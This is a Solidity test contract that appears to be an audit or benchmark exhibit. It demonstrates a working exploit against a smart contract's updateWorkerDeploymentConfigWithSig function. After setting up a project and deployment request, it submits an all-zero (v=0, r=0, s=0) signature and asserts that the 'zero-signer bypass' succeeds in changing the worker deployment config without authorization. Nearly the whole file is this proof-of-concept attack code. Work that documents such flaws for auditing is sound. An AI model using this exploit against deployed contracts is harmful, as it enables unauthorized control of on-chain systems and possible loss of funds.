// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_268_L14_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        bytes32 pid = bytes32(uint256(0x1234));
        bytes32 req = _setup(pid);

        // Malleated / zero signature: v=0, r=0, s=0.
        bytes memory sig = abi.encodePacked(bytes32(0), bytes32(0), uint8(0));
        bytes memory data = abi.encodeWithSignature(
            "updateWorkerDeploymentConfigWithSig(address,bytes32,bytes32,string,bytes)",
            address(mockToken),
            pid,
            req,
            "updated-config",
            sig
        );

        bool ok = _bypass("zeroSignerUpdate", address(blueprint), data);
        assertTrue(ok, "zero-signer bypass failed");
    }

    function _setup(bytes32 pid) private returns (bytes32 req) {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        vm.prank(address(0xB0B));
        req = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "url");

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, req);
    }
}
